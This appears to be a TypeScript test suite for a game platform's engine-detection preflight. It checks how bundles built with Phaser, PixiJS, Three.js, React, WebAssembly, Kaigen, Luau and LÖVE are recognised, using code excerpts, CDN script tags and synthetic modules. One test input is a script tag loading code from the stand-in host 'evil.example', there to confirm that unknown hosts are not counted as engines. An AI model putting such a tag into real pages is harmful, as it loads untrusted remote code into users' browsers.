  assert.deepEqual([(await game(phaser4)).engine?.id, (await game(phaser4)).engine?.version], ['phaser', '4.2.1']);
  const react19 = 'var Mr=Symbol.for(`react.transitional.element`),Nr=Symbol.for(`react.portal`),Pr=Symbol.for(`react.fragment`);';
  assert.equal((await game(react19)).engine?.id, 'react');
  const three = 'typeof window<`u`&&(window.__THREE__?Me(`WARNING: Multiple instances of Three.js being imported.`):window.__THREE__=`182`);';
  assert.equal((await game(three)).engine?.version, 'r182');
  const kaplay = KAPLAY.replace('"kaplay.cancel"', '`kaplay.cancel`');
  assert.equal((await game(kaplay)).engine?.id, 'kaplay');
  /* Its banner URL is still read as Phaser's default rather than as a host it calls. */
  const config = phaser4 + ';function Config(e){this.gameURL=c(e,`url`,`https://phaser.io/`+i.LOG_VERSION)}';
  assert.deepEqual(codes(await game(config), 'note').filter((code) => code === 'engine-default' || code === 'external-hosts'), ['engine-default']);
  /* The quotes still have to match: a backtick opened and a quote closed is no literal. */
  assert.equal((await game('e.exports={VERSION:`4.2.1",LOG_VERSION:`v4021`}')).engine?.id, 'custom');
});

/* Excerpts copied from the published builds on jsDelivr on 3 Dec 2026 (pixi.js 3.0.11 to
   7.4.2, phaser 2.6.2, phaser-ce 2.20.0, phaser 3.80.1, three 0.100.0, playcanvas 2.3.0).
   Every one of those read as custom code, because each probe had been written from the
   newest release of its library: no devtools hook before PixiJS 8, no LOG_VERSION before
   Phaser 3.90, no __THREE__ before r128, no data-engine attribute before PlayCanvas 2.4. */
test('older PixiJS, Phaser, Three.js and PlayCanvas builds are named, with their version where it is written', async () => {
  const named = async (code: string) => { const r = (await game(code)).engine; return [r?.id, r?.version ?? null]; };
  /* Singularity's own bundle (PixiJS 7.4.3 under React 18), which read as React and so as a
     plain page: PixiJS ranks first and React is kept beside it. */
  const singularity = 'var gb=Symbol.for("react.element"),ib=Symbol.for("react.fragment");if("undefined"!==typeof __REACT_DEVTOOLS_GLOBAL_HOOK__){}'
    + '}=this;t.runners.init.emit(t.options),e.hello&&console.log(`PixiJS 7.4.3 - ${t.rendererLogId} - https://pixijs.com`),t.resize(t.screen.width,t.screen.height)';
  const both = (await game(singularity)).engine;
  assert.deepEqual([both?.id, both?.version, both?.also.map((engine) => engine.id)], ['pixijs', '7.4.3', ['react']]);
  assert.deepEqual(await named('globalThis.console&&globalThis.console.log("PixiJS 6.5.10 - "+t+" - http://www.pixijs.com/");Kt=!0'), ['pixijs', '6.5.10']);
  assert.deepEqual(await named('var Ft="5.3.12";window.console&&window.console.log("PixiJS "+Ft+" - "+t+" - http://www.pixijs.com/");Nt=!0'), ['pixijs', '5.3.12']);
  /* `w.VERSION` is a property, so the `w` declared nearby is not read as PixiJS's version. */
  assert.deepEqual(await named('var w="1.2.3";r.VERSION="4.8.9";window.console&&window.console.log("PixiJS "+w.VERSION+" - "+t+" - http://www.pixijs.com/");X=!0'), ['pixijs', null]);
  assert.deepEqual(await named('e.log("Pixi.js "+i.VERSION+" - "+t+" - http://www.pixijs.com/");n._saidHello=!0'), ['pixijs', null]);
  /* A credit line is not the library, and Phaser 2's own banner names its Pixi fork. */
  assert.deepEqual(await named('document.title="Made with PixiJS 7.4.3";'), ['custom', null]);
  const phaser2 = 'var c=c||{VERSION:"2.6.2",GAMES:[],AUTO:0,CANVAS:1,WEBGL:2,HEADLESS:3,NONE:0};'
    + 'for(var f=["%c %c %c Phaser v"+a+" | Pixi.js | "+b+" | "+d+"  %c %c %c http://phaser.io %c♥%c♥%c♥","background: #fb8cb3"];;)break;';
  const two = (await game(phaser2)).engine;
  assert.deepEqual([two?.id, two?.version, two?.also.map((engine) => engine.id)], ['phaser', '2.6.2', []]);
  assert.deepEqual(await named('X=X||{VERSION:"2.20.0",AUTO:0,CANVAS:1,WEBGL:2};this.device.ie)console.log("Phaser v"+t+" | Pixi.js | "+e+" | "+i+" | http://phaser.io");'), ['phaser', '2.20.0']);
  assert.deepEqual(await named('var s={VERSION:"3.80.1",BlendModes:i(10312),ScaleModes:i(29795),AUTO:0,CANVAS:1,WEBGL:2};'
    + 'window.console&&console.log("Phaser v"+s.VERSION+" / https://phaser.io");'), ['phaser', '3.80.1']);
  /* Phaser's constants alone are a common shape, and a game naming Phaser in its credits is not Phaser. */
  assert.deepEqual(await named('var s={VERSION:"3.80.1",BlendModes:0,AUTO:0};'), ['custom', null]);
  assert.deepEqual(await named('credits.textContent="Phaser v3 / https://phaser.io";'), ['custom', null]);
  assert.deepEqual(await named('l.REVISION="100";l.MOUSE={LEFT:0,MIDDLE:1,RIGHT:2};null===d&&console.warn("THREE.WebGLRenderer: "+c+" extension not supported.")'), ['threejs', 'r100']);
  assert.deepEqual(await named('var REVISION="100";'), ['custom', null]);
  assert.deepEqual(await named('var a="GpuTimings",o="2.3.0",h="e8bd6e8";'
    + 't+="let device = pc.app ? pc.app.graphicsDevice : pc.Application.getApplication().graphicsDevice;\\n"'), ['playcanvas', '2.3.0']);
});

/* Sniper Arena 3D (three r128 from cdnjs) and Beat Overdrive (three 0.160.1 through import()
   from jsDelivr), both read as Canvas 2D on 3 Dec 2026 and shelved as plain pages. */
test('a library loaded from a public CDN is named, and an address that loads nothing is not', async () => {
  const hud = 'const c=document.querySelector("canvas").getContext("2d");c.fillRect(0,0,9,9);';
  const onPage = async (head: string, code = hud) => {
    const html = `<!doctype html><html><head>${head}</head><body><canvas></canvas><script type="module" src="./assets/index.js"></script></body></html>`;
    const r = (await platformPreflight([file('index.html', html), file('assets/index.js', code)])).engine;
    return [r?.id, r?.name, r?.version ?? null, r?.evidence];
  };
  assert.deepEqual(await onPage('<script src="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js"></script>'),
    ['threejs', 'Three.js', 'r128', 'loaded from cdnjs.cloudflare.com in index.html']);
  assert.deepEqual(await onPage('', `const THREE = await import("https://cdn.jsdelivr.net/npm/three@0.160.1/build/three.module.js");${hud}`),
    ['threejs', 'Three.js', 'r160', 'loaded from cdn.jsdelivr.net in assets/index.js']);
  assert.deepEqual((await onPage('<script type="importmap">{"imports":{"three":"https://unpkg.com/three@0.170.0/build/three.module.js"}}</script>')).slice(0, 3),
    ['threejs', 'Three.js', 'r170']);
  assert.deepEqual((await onPage('', `import Phaser from "https://esm.sh/phaser@3.80.1";${hud}`)).slice(0, 3), ['phaser', 'Phaser', '3.80.1']);
  assert.deepEqual((await onPage('<script src="https://pixijs.download/v7.4.2/pixi.min.js"></script>')).slice(0, 3), ['pixijs', 'PixiJS', '7.4.2']);
  /* A range is the CDN's choice, not a version the game was built against. */
  assert.deepEqual((await onPage('<script src="https://cdn.jsdelivr.net/npm/phaser@3/dist/phaser.min.js"></script>')).slice(0, 3), ['phaser', 'Phaser', null]);
  assert.deepEqual((await onPage('', `const s=document.createElement("script");s.src="https://cdn.jsdelivr.net/npm/pixi.js@8.6.6/dist/pixi.min.js";${hud}`)).slice(0, 3),
    ['pixijs', 'PixiJS', '8.6.6']);
  /* A commented-out tag, a link, and a package that is not an engine load no engine. */
  assert.deepEqual((await onPage('<!-- <script src="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js"></script> -->')).slice(0, 2), ['custom', 'Canvas 2D']);
  assert.deepEqual((await onPage('<!-- an old note <script src="https://unpkg.com/three@0.150.0/build/three.min.js">')).slice(0, 2), ['custom', 'Canvas 2D']);
  assert.deepEqual((await onPage('<a href="https://cdn.jsdelivr.net/npm/three@0.160.1/">three.js</a>')).slice(0, 2), ['custom', 'Canvas 2D']);
  assert.deepEqual((await onPage('<script src="https://cdn.jsdelivr.net/npm/howler@2.2.4/dist/howler.min.js"></script>')).slice(0, 2), ['custom', 'Canvas 2D']);
  assert.deepEqual((await onPage('<script src="https://evil.example/npm/three@0.160.1/three.js"></script>')).slice(0, 2), ['custom', 'Canvas 2D']);
  /* A picture in a package's folder is not the package's code (review of the branch). */
  assert.deepEqual((await onPage('<img src="https://cdn.jsdelivr.net/npm/phaser@3.80.1/logo.png">')).slice(0, 2), ['custom', 'Canvas 2D']);
  /* Attribute names have no case, `<!-->` is a whole comment to the parser, esm.sh prefixes
     its build, PixiJS 7's parts are @pixi packages, and a name Object.prototype carries is
     still no package of ours. */
  assert.deepEqual((await onPage('<SCRIPT SRC="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js"></SCRIPT>')).slice(0, 3), ['threejs', 'Three.js', 'r128']);
  assert.deepEqual((await onPage('<!--><script src="https://cdnjs.cloudflare.com/ajax/libs/phaser/3.60.0/phaser.min.js"></script>')).slice(0, 3), ['phaser', 'Phaser', '3.60.0']);
  assert.deepEqual((await onPage('', `import * as THREE from "https://esm.sh/v135/three@0.160.0";${hud}`)).slice(0, 3), ['threejs', 'Three.js', 'r160']);
  assert.deepEqual((await onPage('', `import { Application } from "https://cdn.skypack.dev/@pixi/app@7.4.2";${hud}`)).slice(0, 3), ['pixijs', 'PixiJS', '7.4.2']);
  assert.deepEqual((await onPage('<script src="https://unpkg.com/constructor@1.0.0/index.js"></script>')).slice(0, 2), ['custom', 'Canvas 2D']);
});

/* Simulador Presidencial Global, 27 Nov 2026: React 18 never writes the transitional
   element symbol React 19 is found by, so it was sealed as custom code. */
test('React 18 is named from react-dom, and its element symbols alone are not React', async () => {
  const react18 = 'var gb=Symbol.for("react.element"),hb=Symbol.for("react.portal"),ib=Symbol.for("react.fragment");'
    + 'if("undefined"!==typeof __REACT_DEVTOOLS_GLOBAL_HOOK__){var ag=__REACT_DEVTOOLS_GLOBAL_HOOK__;}';
  assert.equal((await game(react18)).engine?.id, 'react');
  /* A library that checks for React elements (react-is inside a component kit) is not the app. */
  assert.equal((await game('var a=Symbol.for("react.element"),b=Symbol.for("react.fragment");')).engine?.id, 'custom');
});

test('custom code is named for what it draws with, and a renderer of its own stays Custom', async () => {
  const named = async (code: string) => { const r = await game(code); return [r.engine?.id, r.engine?.name]; };
  assert.deepEqual(await named('const c=document.querySelector("canvas").getContext("2d");c.fillRect(0,0,9,9);'), ['custom', 'Canvas 2D']);
  assert.deepEqual(await named('const c=e.getContext(`2d`,{alpha:!1});'), ['custom', 'Canvas 2D']);
  assert.deepEqual(await named('document.body.append(Object.assign(document.createElement("button"),{textContent:"Deal"}));'), ['custom', 'HTML and DOM']);
  assert.deepEqual(await named('const gl=canvas.getContext("webgl2");gl.clearColor(0,0,0,1);'), ['custom', 'Custom']);
  /* A 2D canvas for the text beside a WebGL renderer is still a renderer somebody wrote. */
  assert.deepEqual(await named('const t=a.getContext("2d"),gl=b.getContext("webgl");'), ['custom', 'Custom']);
  assert.deepEqual(await named('if(navigator.gpu){adapter=await navigator.gpu.requestAdapter()}const c=e.getContext("2d");'), ['custom', 'Custom']);
  /* A context asked for by a name this cannot read could be anything. */
  assert.deepEqual(await named('const kind=pick();const c=e.getContext(kind);'), ['custom', 'Custom']);
  assert.deepEqual(await named('const off=canvas.transferControlToOffscreen();worker.postMessage(off,[off]);'), ['custom', 'Custom']);
  /* Each call is read on its own, so a 2D call in the same file does not vouch for the rest:
     the usual WebGL fallback loop, a helper that takes the name, and the two call shapes a
     plain `.getContext(` would miss (review of the branch, 27 Nov 2026). */
  assert.deepEqual(await named('for(const n of["webgl2","webgl"]){gl=c.getContext(n);if(gl)break}const t=d.getContext("2d");'), ['custom', 'Custom']);
  assert.deepEqual(await named('function get(n){return canvas.getContext(n,attrs)}gl=get("webgl");t=tc.getContext("2d");'), ['custom', 'Custom']);
  assert.deepEqual(await named('const gl=c.getContext?.("webgl2");'), ['custom', 'Custom']);
  assert.deepEqual(await named('const gl=c["getContext"]("webgl2");'), ['custom', 'Custom']);
  assert.deepEqual(await named('const g=c.getContext?.(`2d`),h=d[\'getContext\']("2d",{alpha:false});'), ['custom', 'Canvas 2D']);
  assert.deepEqual(await named('const b=c.getContext("bitmaprenderer");'), ['custom', 'Custom']);
  /* Each says why in its evidence, and none in the bare "custom code" every scan before
     27 Nov 2026 sealed, which /jam's genre split reads as a plain page or canvas. */
  assert.equal((await game('const gl=canvas.getContext("webgl2");')).engine?.evidence, 'custom code with a WebGL or WebGPU renderer of its own in assets/index.js');
  assert.equal((await game('const c=e.getContext(kind);')).engine?.evidence, 'custom code asking for a canvas context this check cannot read in assets/index.js');
  assert.notEqual((await game('document.title="x";')).engine?.evidence, 'custom code');
});

/* Each LittleJS shape needs its WebGL fallback message beside it: a credit line with the
   banner, or two constants that happen to say LittleJS, are not the engine. */
test('a LittleJS banner or name constant alone, without the engine beside it, is not LittleJS', async () => {
  for (const code of ['const credit="LittleJS Engine v1.28.0";', 'var a="LittleJS",b="1.28.0";']) {
    assert.notEqual((await game(code)).engine?.id, 'littlejs', code);
    assert.equal((await game(`${code}console.error("LittleJS: WebGL can not draw on this device, using Canvas2D");`)).engine?.version, '1.28.0', code);
  }
  assert.equal((await game('console.log("LittleJS Engine v1.29.0-beta");console.error("LittleJS: WebGL can not draw on this device, using Canvas2D");')).engine?.version ?? null, null,
    'a version the pattern does not end cleanly on is no version, not a truncated one');
});

/* A signature that opened with `[\w$]+` backtracked over every long word run, and a 2 MB
   base64 string in text-evidence's fixtures held the suite at 100% CPU for 23 minutes
   before the LittleJS constants pattern was anchored on its `=` (24 Oct 2026). Every
   registry pattern has to stay linear on the inputs a bundle really carries. */
test('engine signatures stay fast on long word runs and long whitespace', async () => {
  const { detectEngine } = await import('../src/engines');
  /* And the shapes that restart the older-build and CDN readers at every character: each
     cost seconds before their windows were bounded and their hosts written into the pattern. */
  for (const text of ['A'.repeat(2_000_000), `x="${'A'.repeat(2_000_000)}"`, `${'a'.repeat(500_000)}=${' '.repeat(100_000)}`,
    `${'Pixi.js "+'.repeat(400_000)}pixijs.com`, `${'Phaser v${'.repeat(400_000)}phaser.io`, ':"//'.repeat(1_000_000),
    ':"//unpkg.com/a"'.repeat(250_000), '<!--'.repeat(1_000_000), `import${' '.repeat(4_000_000)}`]) {
    const started = performance.now();
    detectEngine(['a.js'], [{ path: 'a.js', text }], { complete: true });
    assert.ok(performance.now() - started < 2000, `${Math.round(performance.now() - started)} ms on a ${text.length}-character input`);
  }
});

/* -------------------------------------------------------------------------- */
/* Raw WebAssembly, Luau and a real love.js export                            */
/* -------------------------------------------------------------------------- */

const leb = (value: number) => { const out: number[] = []; do { let b = value & 0x7f; value >>>= 7; if (value) b |= 0x80; out.push(b); } while (value); return out; };
const wasmName = (text: string) => { const b = [...new TextEncoder().encode(text)]; return [...leb(b.length), ...b]; };
const wasmSection = (id: number, body: number[]) => [id, ...leb(body.length), ...body];
/** A module that imports each name as a function from `env` and holds each text in a
 * custom section of its own, which is all a structural reading looks at. */
function wasmWith({ imports = [], custom = [] }: { imports?: string[]; custom?: [string, string][] } = {}): Uint8Array {
  const out = [0, 0x61, 0x73, 0x6d, 1, 0, 0, 0];
  if (imports.length) out.push(...wasmSection(1, [1, 0x60, 0, 0]),
    ...wasmSection(2, [...leb(imports.length), ...imports.flatMap((name) => [...wasmName('env'), ...wasmName(name), 0, 0])]));
  for (const [title, text] of custom) out.push(...wasmSection(0, [...wasmName(title), ...new TextEncoder().encode(text)]));
  return new Uint8Array(out);
}
const SIGNATURES = JSON.parse(readFileSync(new URL('./fixtures/engine-signatures.json', import.meta.url), 'utf8')) as
  { id: string; path: string; text: string; paths: string[]; kind: string; wasm?: { path: string; base64: string }[] }[];
const sample = (id: string, test: (row: typeof SIGNATURES[number]) => boolean = () => true) => SIGNATURES.find((row) => row.id === id && test(row))!;
const RAW_PAGE = '<!doctype html><canvas id="c"></canvas><script type="module" src="./main.js"></script>';
const RAW_LOADER = 'const { instance } = await WebAssembly.instantiateStreaming(fetch("game.wasm"), { env: { draw } });\ninstance.exports.start();';
const RAW_MODULE = wasmWith({ imports: ['draw'] });

test('a Kaigen module is Kaigen whatever its glue says, and a licence stamp alone is not', async () => {
  // The glue's names split across strings, so no text could match. The module decides.
  const hidden = 'const n=["js_gpu_get_supported_","compressed_formats"].join(""),m=WebAssembly.Module["custom"+"Sections"](mod,"hz_"+"flags");';
  const result = await kaigenGame(hidden, KAIGEN_WASM);
  assert.equal(result.engine?.id, 'kaigen', JSON.stringify(result.engine));
  assert.deepEqual(result.engine?.licences, ['kaigen']);
  // The stamp in a module with neither Kaigen section asks for the statement and names nothing.
  const stampOnly = wasmWith({ imports: ['a'], custom: [['notes', 'HZLICSTAMP1|SYNTHETIC-NOT-A-LICENCE|']] });
  const lone = await kaigenGame(hidden, stampOnly);
  assert.equal(lone.engine?.id, 'threejs', 'a stamp is not an identity and grants nothing');
  assert.deepEqual(lone.engine?.licences, ['kaigen']);
});

/* Kaigen 0.7.1.001 shortened its function names, so the Starting Template a creator
   deployed on 18 Nov 2026 imported neither of the names 0.6.2 had and was refused the Kaigen
   lane. Its founder said the names are not stable and named the hzlic section, opening with
   HZLICSTAMP1, as the mark every web build carries; the 0.7.1 export also kept hz_flags.
   Both fixtures are synthetic (fixtures/synthetic_kaigen.py). */
const KAIGEN_ROWS = SIGNATURES.filter((row) => row.id === 'kaigen' && row.wasm);
const kaigenBytes = (index: number) => new Uint8Array(Buffer.from(KAIGEN_ROWS[index]!.wasm![0]!.base64, 'base64'));

test('a Kaigen 0.7.1 export with shortened names, and one marked only by hzlic, are Kaigen 0.7.1.001', async () => {
  for (const index of [1, 2]) {
    const result = await kaigenGame(KAIGEN_ROWS[index]!.text, kaigenBytes(index));
    assert.equal(result.engine?.id, 'kaigen', `row ${index}: ${JSON.stringify(result.engine)}`);
    assert.equal(result.engine?.version, '0.7.1.001');
    assert.deepEqual(result.engine?.licences, ['kaigen']);
    assert.ok(!result.findings.some((finding) => finding.code === 'engine-licence-stamp' && /not recognised/.test(finding.title)));
  }
});

test('hzlic counts only as a section that opens with the stamp, never as words', async () => {
  const words = 'const s="hzlic HZLICSTAMP1 hz_flags";';
  for (const wasm of [wasmWith({ imports: ['a'], custom: [['hzlic', 'HZLICSTAMP2|SYNTHETIC']] }),
    wasmWith({ imports: ['a'], custom: [['hzlicx', 'HZLICSTAMP1|SYNTHETIC']] }), EMPTY_WASM]) {
    const result = await kaigenGame(words, wasm);
    assert.notEqual(result.engine?.id, 'kaigen', JSON.stringify(result.engine));
    assert.ok(!result.engine?.also.some((engine) => engine.id === 'kaigen'));
  }
});

/** detectEngine over a page, its scripts and its modules, read completely unless told otherwise. */
async function detected(scripts: Record<string, string>, modules: Record<string, Uint8Array>, extra: string[] = [], complete = true) {
  const { detectEngine, wasmModule } = await import('../src/engines');
  const sources = Object.entries({ 'index.html': RAW_PAGE, ...scripts }).map(([path, text]) => ({ path, text }));
  return detectEngine([...sources.map((s) => s.path), ...Object.keys(modules), ...extra], sources,
    { complete, wasm: Object.entries(modules).map(([path, bytes]) => wasmModule(path, bytes)) });
}

test('a page that instantiates a module it names, with nothing else recognised, is raw WebAssembly', async () => {
  const result = await preflight([file('index.html', RAW_PAGE), file('main.js', RAW_LOADER), module('game.wasm', RAW_MODULE)]);
  assert.equal(result.engine?.id, 'webassembly', JSON.stringify(result.engine));
  assert.equal(result.engine?.name, 'WebAssembly');
  assert.equal(result.engine?.version, null);
  assert.deepEqual(result.engine?.also, []);
  assert.equal(result.engine?.evidence, 'game.wasm, loaded by WebAssembly.instantiateStreaming in main.js');
  // The synchronous pair, and a hashed, precompressed module the page names without its suffix.
  const sync = await detected({ 'main.js': 'const m=new WebAssembly.Module(bytes),i=new WebAssembly.Instance(m,{});fetch("assets/game-Ab12.wasm")' },
    { 'assets/game-Ab12.wasm.br': RAW_MODULE });
  assert.equal(sync.id, 'webassembly');
  assert.equal((await detected({ 'main.js': 'WebAssembly.compileStreaming(fetch("./zig-out/bin/game.wasm"))' }, { 'zig-out/bin/game.wasm': wasmWith() })).id, 'webassembly');
});

/* fixtures/assemblyscript-raw is a real raw build: game.js and game.wasm are exactly what
   AssemblyScript 0.28.9 wrote on 4 Nov 2026 for `asc game.ts --outFile game.wasm --bindings
   esm --optimize`, from four lines that import `draw` from env and export `tick`. The page
   is hand-written. The glue compiles the module with WebAssembly.compileStreaming and names
   no toolchain, which is what raw WebAssembly means here. */
test('a real AssemblyScript build is raw WebAssembly and passes clean', async () => {
  const root = fileURLToPath(new URL('./fixtures/assemblyscript-raw/', import.meta.url));
  const files = walk(root).map((full) => ({ path: relative(root, full).split(sep).join('/'), size: statSync(full).size,
    text: async () => readFileSync(full, 'utf8'), bytes: async () => new Uint8Array(readFileSync(full)) }));
  const result = await platformPreflight(files);
  assert.equal(result.engine?.id, 'webassembly', JSON.stringify(result.engine));
  assert.equal(result.engine?.evidence, 'game.wasm, loaded by WebAssembly.instantiate in game.js');
  assert.equal(result.ok, true, JSON.stringify(result.findings));
  assert.deepEqual(codes(result, 'warning'), []);
});

test('raw WebAssembly loses to every engine that is recognised, and is never reported beside one', async () => {
  const cases: [string, Record<string, string>, Record<string, Uint8Array>, string[]][] = [
    ['threejs', { 'main.js': `${THREE}\n${RAW_LOADER}` }, { 'game.wasm': RAW_MODULE }, []],
    ['unity', { 'Build/game.loader.js': `function createUnityInstance(){}\n${RAW_LOADER}` }, { 'Build/game.wasm': RAW_MODULE }, ['Build/game.data']],
    ['godot', { 'index.js': `const GODOT_CONFIG = {}; const GodotFS = {};\n${RAW_LOADER}` }, { 'index.wasm': RAW_MODULE }, ['index.pck']],
    ['emscripten', { 'main.js': `${sample('emscripten').text}\n${RAW_LOADER}` }, { 'game.wasm': RAW_MODULE }, []],
    ['go', { 'wasm_exec.js': sample('go').text, 'main.js': RAW_LOADER }, { 'game.wasm': RAW_MODULE }, []],
    ['rust', { 'main.js': `${sample('rust').text}\n${RAW_LOADER}` }, { 'game.wasm': RAW_MODULE }, []],
    ['kaigen', { 'main_worker.js': `${KAIGEN.text}\n${RAW_LOADER}` }, { 'game.wasm': KAIGEN_WASM }, []],
  ];
  for (const [id, scripts, modules, extra] of cases) {
    const report = await detected(scripts, modules, extra);
    assert.equal(report.id, id, JSON.stringify(report));
    assert.ok(!report.also.some((engine) => engine.id === 'webassembly'), id);
  }
});

/* Each of these is a toolchain the registry recognises only in part: its full signature is
   missing, and what is left still names it. Calling them raw would be a confident wrong
   answer, so they stay custom, which is what they were before raw WebAssembly had a name. */
test('glue or a module that names a toolchain keeps a bundle custom, not raw WebAssembly', async () => {
  const glue = [
    'var wasmBinaryFile="game.wasm";function instantiateArrayBuffer(b,i){return WebAssembly.instantiate(b,i)}',
    `err(\`failed to asynchronously prepare wasm: \${reason}\`);${RAW_LOADER}`,
    '// This emscripten-generated code\nWebAssembly.instantiateStreaming(fetch("game.wasm"),info)',
    `imports.wbg.__wbg_log_1=function(){};${RAW_LOADER}`,
    `const go=new Go();WebAssembly.instantiateStreaming(fetch("game.wasm"),go.importObject)`,
    `const j={"syscall/js.valueGet":()=>{}};${RAW_LOADER}`,
    `createUnityInstance(c,{});${RAW_LOADER}`, `const GODOT_CONFIG={};${RAW_LOADER}`, `var EngineLoader={};${RAW_LOADER}`,
    `WebAssembly.Module.customSections(m,"hz_flags");${RAW_LOADER}`,
  ];
  for (const text of glue) assert.equal((await detected({ 'main.js': text }, { 'game.wasm': RAW_MODULE })).id, 'custom', text);
  for (const name of ['emscripten_resize_heap', '_emscripten_memcpy_js', '__syscall_openat', 'invoke_vii', '__wbg_log_1', '__wbindgen_throw', 'runtime.wasmExit', 'syscall/js.valueGet']) {
    assert.equal((await detected({ 'main.js': RAW_LOADER }, { 'game.wasm': wasmWith({ imports: ['draw', name] }) })).id, 'custom', name);
  }
  // Kaigen's section, or an engine's licence stamp alone, in a module whose glue says nothing.
  // hz_flags or hzlic is Kaigen itself (18 Nov 2026); hz_memory names no engine and is not raw.
  assert.equal((await detected({ 'main.js': RAW_LOADER }, { 'game.wasm': wasmWith({ custom: [['hz_flags', '']] }) })).id, 'kaigen');
  assert.equal((await detected({ 'main.js': RAW_LOADER }, { 'game.wasm': wasmWith({ custom: [['hz_memory', '']] }) })).id, 'custom');
  assert.equal((await detected({ 'main.js': RAW_LOADER }, { 'game.wasm': wasmWith({ imports: ['draw'], custom: [['notes', 'HZLICSTAMP1|SYNTHETIC']] }) })).id, 'custom');
  // Glue read from a precompressed script is glue all the same.
  assert.equal((await detected({ 'main.js': RAW_LOADER, 'glue.js.br': 'var wasmBinaryFile="other.wasm";' }, { 'game.wasm': RAW_MODULE })).id, 'custom');
  const stamped = await preflight([file('index.html', RAW_PAGE), file('main.js', RAW_LOADER),
    module('game.wasm', wasmWith({ imports: ['draw'], custom: [['notes', 'HZLICSTAMP1|SYNTHETIC']] }))]);
  assert.equal(stamped.engine?.id, 'custom');
  assert.deepEqual(stamped.engine?.licences, ['kaigen']);
});

test('a module the page does not name, bytes that are not a module, or an unread script is not raw WebAssembly', async () => {
  assert.equal((await detected({ 'main.js': RAW_LOADER.replace('game.wasm', 'level.wasm') }, { 'game.wasm': RAW_MODULE })).id, 'custom');
  assert.equal((await detected({ 'main.js': RAW_LOADER.replace('game.wasm', 'my_game.wasm') }, { 'game.wasm': RAW_MODULE })).id, 'custom', 'my_game.wasm does not name game.wasm');
  assert.equal((await detected({ 'main.js': RAW_LOADER }, { 'game.wasm': new TextEncoder().encode('not a module') })).id, 'custom');
  assert.equal((await detected({ 'main.js': RAW_LOADER }, { 'game.wasm': new Uint8Array([0, 0x61, 0x73, 0x6d, 1, 0, 0, 0, 2, 9]) })).id, 'custom', 'a module cut short');
  assert.equal((await detected({ 'main.js': 'const memory = new WebAssembly.Memory({ initial: 1 }); fetch("game.wasm")' }, { 'game.wasm': RAW_MODULE })).id, 'custom', 'no module compiled');
  assert.equal((await detected({ 'NOTES.md': RAW_LOADER, 'main.js': 'fetch("game.wasm")' }, { 'game.wasm': RAW_MODULE })).id, 'custom', 'the call is not in a page script');
  const partial = await detected({ 'main.js': RAW_LOADER }, { 'game.wasm': RAW_MODULE }, [], false);
  assert.equal(partial.id, 'custom');
  assert.match(partial.evidence, /incomplete/);
});

test('a validated SWF or jsdos payload replaces raw WebAssembly rather than standing beside it', async () => {
  const { withRawRuntimeEvidence } = await import('../src/engines');
  const raw = await detected({ 'main.js': RAW_LOADER }, { 'game.wasm': RAW_MODULE });
  const receipt = { engine: 'ruffle' as const, format: 'swf' as const, path: 'movie.swf', sha256: 'a'.repeat(64), bytes: 8, expandedBytes: 8, memberCount: 1, complete: true, manualReviewRequired: false };
  const merged = withRawRuntimeEvidence(raw, [receipt]);
  assert.equal(merged.id, 'ruffle');
  assert.deepEqual(merged.also, []);
  assert.equal(withRawRuntimeEvidence(raw, []).id, 'webassembly');
});

/* Luau's VM carries two messages no other Lua does (VM/src/lvmload.cpp, VM/src/ldebug.cpp).
   The module samples are synthetic: a header and one custom section holding the two
   messages copied from @luau-rs/luau 0.739.0's 3 MB module, as Bevy's are. */
test('Luau is named from its VM messages, in its module or in a single-file build, ahead of the Rust glue around it', async () => {
  const { detectEngine, wasmModule } = await import('../src/engines');
  const bindgen = sample('luau', (row) => Boolean(row.wasm));
  const modules = bindgen.wasm!.map((row) => wasmModule(row.path, new Uint8Array(Buffer.from(row.base64, 'base64'))));
  const named = detectEngine([bindgen.path, ...bindgen.paths], [bindgen], { complete: true, wasm: modules });
  assert.equal(named.id, 'luau');
  assert.deepEqual(named.also.map((engine) => engine.id), ['rust']);
  assert.match(named.evidence, /assets\/luau_wasm_bg\.wasm$/);
  const single = sample('luau', (row) => !row.wasm);
  assert.equal(detectEngine([single.path], [single], { complete: true }).id, 'luau');
  // wasmoon's Lua 5.4 and LÖVE's Lua stay themselves: neither carries the two messages.
  assert.equal(detectEngine(['index.js'], [sample('wasmoon')], { complete: true }).id, 'wasmoon');
  assert.equal(detectEngine(['love.js'], [sample('love2d', (row) => row.kind === 'exported-game-runtime')], { complete: true }).id, 'love2d');
});

test('one VM message, the messages outside a module, or no loader is not Luau', async () => {
  const bindgen = sample('luau', (row) => Boolean(row.wasm));
  const glue = { 'assets/luau_wasm.js': bindgen.text };
  const one = await detected(glue, { 'assets/luau_wasm_bg.wasm': wasmWith({ custom: [['strings', 'attempt to modify a readonly table']] }) });
  assert.equal(one.id, 'rust', 'one message is not the VM');
  const words = new TextEncoder().encode('%s: bytecode version mismatch (expected [%d..%d], got %d) attempt to modify a readonly table');
  assert.equal((await detected(glue, { 'assets/luau_wasm_bg.wasm': words })).id, 'rust', 'the messages in bytes that are not a module');
  const single = sample('luau', (row) => !row.wasm);
  const unloaded = single.text.replace(/WebAssembly\.instantiate/g, 'Assembled.instantiate');
  assert.notEqual((await detected({ 'Luau.Web.js': unloaded }, {})).id, 'luau', 'the messages with nothing that loads a module');
});

/* The real exports, when somebody points at them: OPENGAME_LOVEJS_EXPORT=<folder>, either
   one export or a folder of them. Built on 4 Nov 2026 by love.js 11.4.1 from
   scripts/engine-fixtures/native/lovejs, compat and threaded, both named LÖVE. */
test('real love.js exports are LÖVE', { skip: !process.env.OPENGAME_LOVEJS_EXPORT && 'set OPENGAME_LOVEJS_EXPORT to a love.js export or a folder of them' }, async () => {
  const top = process.env.OPENGAME_LOVEJS_EXPORT!;
  const roots = existsSync(join(top, 'love.js')) ? [top] : readdirSync(top).map((name) => join(top, name)).filter((dir) => existsSync(join(dir, 'love.js')));
  assert.ok(roots.length > 0, `no love.js export under ${top}`);
  for (const root of roots) {
    const files = walk(root).map((full) => ({ path: relative(root, full).split(sep).join('/'), size: statSync(full).size,
      text: async () => readFileSync(full, 'utf8'), bytes: async () => new Uint8Array(readFileSync(full)) }));
    const result = await platformPreflight(files);
    assert.equal(result.engine?.id, 'love2d', `${root}: ${JSON.stringify(result.engine)}`);
    assert.ok(!result.engine?.also.some((engine) => engine.id === 'webassembly'), root);
  }
});
